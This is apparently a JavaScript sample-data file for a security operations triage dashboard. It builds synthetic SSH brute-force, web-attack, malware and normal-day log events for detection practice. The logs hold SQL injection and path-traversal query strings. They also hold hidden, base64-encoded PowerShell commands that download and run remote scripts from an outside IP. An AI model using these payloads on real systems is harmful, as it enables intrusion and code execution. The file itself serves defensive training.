/* Sample log data for the Mini SOC Triage dashboard. No network, no real logs. */
(function (global) {
  "use strict";

  function at(base, seconds) {
    return new Date(Date.parse(base) + seconds * 1000).toISOString();
  }

  // PowerShell -EncodedCommand uses base64 of UTF-16LE text.
  function encodePowershell(text) {
    let bin = "";
    for (let i = 0; i < text.length; i++) {
      const code = text.charCodeAt(i);
      bin += String.fromCharCode(code & 0xff) + String.fromCharCode((code >> 8) & 0xff);
    }
    return typeof btoa === "function" ? btoa(bin) : Buffer.from(bin, "binary").toString("base64");
  }

  // ---------- Scenario 1: SSH brute force that ends in a break-in ----------
  function sshScenario() {
    const base = "2026-12-20T01:50:00Z";
    const events = [];
    events.push({ ts: at(base, 480), source: "ssh", host: "bastion", user: "alice", src_ip: "10.0.0.15", action: "login_success" });

    const users = ["root", "admin", "ubuntu", "oracle", "postgres", "test", "pi", "user", "support", "guest", "deploy", "backup"];
    users.forEach(function (u, i) {
      events.push({ ts: at(base, 1200 + i * 14), source: "ssh", host: "web01", user: u, src_ip: "203.0.113.45", action: "login_failed", message: "password failed" });
    });

    events.push({ ts: at(base, 1390), source: "ssh", host: "web01", user: "ubuntu", src_ip: "203.0.113.45", action: "login_success" });
    events.push({ ts: at(base, 1460), source: "linux", host: "web01", user: "ubuntu", src_ip: "203.0.113.45", action: "user_added", new_user: "svc-backup", group: "sudo" });
    events.push({ ts: at(base, 1550), source: "linux", host: "web01", user: "ubuntu", src_ip: "203.0.113.45", action: "log_cleared", message: "/var/log/auth.log was truncated" });
    return events;
  }

  // ---------- Scenario 2: Web attack on a public site ----------
  function webScenario() {
    const base = "2026-12-20T10:00:00Z";
    const events = [];

    const normal = [
      [10, "10.0.0.30", "/", 200], [22, "10.0.0.31", "/pricing", 200], [35, "198.51.100.10", "/", 200],
      [50, "10.0.0.30", "/login", 200], [90, "198.51.100.10", "/products", 200], [140, "10.0.0.31", "/about", 200],
    ];
    normal.forEach(function (n) {
      events.push({ ts: at(base, n[0]), source: "web", host: "shop-web", src_ip: n[1], action: "http_request", method: "GET", path: n[2], status: n[3] });
    });

    const probes = ["/admin", "/wp-login.php", "/phpmyadmin/", "/backup.zip", "/.git/config", "/config.php",
      "/db.sql", "/api/v1/users", "/console", "/manager/html", "/vendor/", "/test.php", "/old/", "/server-status"];
    probes.forEach(function (p, i) {
      events.push({ ts: at(base, 300 + i * 5), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: p, status: 404 });
    });

    events.push({ ts: at(base, 420), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: "/product.php", query: "id=1' OR '1'='1", status: 500 });
    events.push({ ts: at(base, 430), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: "/product.php", query: "id=1 UNION SELECT username,password FROM users", status: 200 });
    events.push({ ts: at(base, 440), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: "/product.php", query: "id=1 AND SLEEP(5)", status: 500 });

    // First the attacker knocks on many ports, before the web probes.
    [21, 22, 23, 25, 80, 110, 143, 443, 3306, 3389].forEach(function (port, i) {
      events.push({ ts: at(base, 240 + i * 2), source: "firewall", host: "edge-fw", src_ip: "198.51.100.77", action: "connection", dst_ip: "203.0.113.20", dst_port: port, status: "blocked" });
    });

    events.push({ ts: at(base, 460), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: "/download", query: "file=../../../../etc/passwd", status: 400 });
    events.push({ ts: at(base, 470), source: "web", host: "shop-web", src_ip: "198.51.100.77", action: "http_request", method: "GET", path: "/files", query: "file=../../wp-config.php", status: 400 });

    return events;
  }

  // ---------- Scenario 3: Workstation malware ----------
  function workstationScenario() {
    const base = "2026-12-20T09:00:00Z";
    const events = [];

    events.push({ ts: at(base, 5), source: "windows", host: "wkstn-07", user: "bob", action: "process_start", process: "explorer.exe" });
    events.push({ ts: at(base, 30), source: "windows", host: "wkstn-07", user: "bob", action: "process_start", process: "chrome.exe" });

    const cmd1 = "IEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156/a.ps1')";
    const cmd2 = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://45.33.32.156/b.ps1')";
    events.push({ ts: at(base, 720), source: "windows", host: "wkstn-07", user: "bob", action: "process_start", process: "powershell.exe", command_line: "powershell.exe -NoP -NonI -W Hidden -Enc " + encodePowershell(cmd1) });
    events.push({ ts: at(base, 760), source: "windows", host: "wkstn-07", user: "bob", action: "process_start", process: "powershell.exe", command_line: "powershell.exe -enc " + encodePowershell(cmd2) });
    events.push({ ts: at(base, 745), source: "firewall", host: "wkstn-07", user: "bob", src_ip: "10.0.0.57", action: "connection", dst_ip: "45.33.32.156", dst_port: 4444, status: "allowed" });

    events.push({ ts: at(base, 840), source: "windows", host: "wkstn-07", user: "bob", action: "user_added", new_user: "backup", group: "administrators" });
    events.push({ ts: at(base, 900), source: "windows", host: "wkstn-07", user: "bob", action: "process_start", process: "notepad.exe" });

    return events;
  }

  // ---------- Scenario 4: A normal day with no attacks ----------
  function normalScenario() {
    const base = "2026-12-20T08:00:00Z";
    const events = [];

    events.push({ ts: at(base, 30), source: "ssh", host: "bastion", user: "alice", src_ip: "10.0.0.15", action: "login_success" });
    events.push({ ts: at(base, 60), source: "ssh", host: "bastion", user: "bob", src_ip: "10.0.0.16", action: "login_success" });

    // Three failed logins from one address - under the rule threshold of five.
    ["alice", "alice", "alice"].forEach(function (u, i) {
      events.push({ ts: at(base, 300 + i * 40), source: "ssh", host: "bastion", user: u, src_ip: "10.0.0.99", action: "login_failed", message: "wrong password" });
    });

    const web = [
      [120, "203.0.113.5", "/", 200], [130, "203.0.113.5", "/products", 200], [200, "198.51.100.10", "/", 200],
      [260, "10.0.0.30", "/login", 200], [310, "203.0.113.5", "/contact", 200],
    ];
    web.forEach(function (n) {
      events.push({ ts: at(base, n[0]), source: "web", host: "shop-web", src_ip: n[1], action: "http_request", method: "GET", path: n[2], status: n[3] });
    });
    // Four 404s - under the scan threshold of ten.
    ["/favicon.ico", "/robots.txt", "/apple-touch-icon.png", "/sitemap.xml"].forEach(function (p, i) {
      events.push({ ts: at(base, 400 + i * 3), source: "web", host: "shop-web", src_ip: "10.0.0.44", action: "http_request", method: "GET", path: p, status: 404 });
    });

    events.push({ ts: at(base, 500), source: "windows", host: "wkstn-02", user: "carol", action: "process_start", process: "outlook.exe" });
    events.push({ ts: at(base, 510), source: "windows", host: "wkstn-02", user: "carol", action: "process_start", process: "teams.exe" });
    events.push({ ts: at(base, 520), source: "windows", host: "wkstn-02", user: "carol", action: "process_start", process: "chrome.exe" });

    events.push({ ts: at(base, 600), source: "firewall", host: "wkstn-02", src_ip: "10.0.0.20", action: "connection", dst_ip: "140.82.112.4", dst_port: 443, status: "allowed" });
    events.push({ ts: at(base, 610), source: "firewall", host: "wkstn-02", src_ip: "10.0.0.20", action: "connection", dst_ip: "140.82.112.4", dst_port: 8443, status: "blocked" });

    return events;
  }

  global.SOC_SAMPLES = {
    ssh: {
      label: "SSH brute force",
      tag: "Break-in",
      events: sshScenario(),
    },
    web: {
      label: "Web attack",
      tag: "Public site",
      events: webScenario(),
    },
    workstation: {
      label: "Workstation malware",
      tag: "Endpoint",
      events: workstationScenario(),
    },
    normal: {
      label: "Normal day",
      tag: "No attack",
      events: normalScenario(),
    },
  };
})(typeof window !== "undefined" ? window : globalThis);
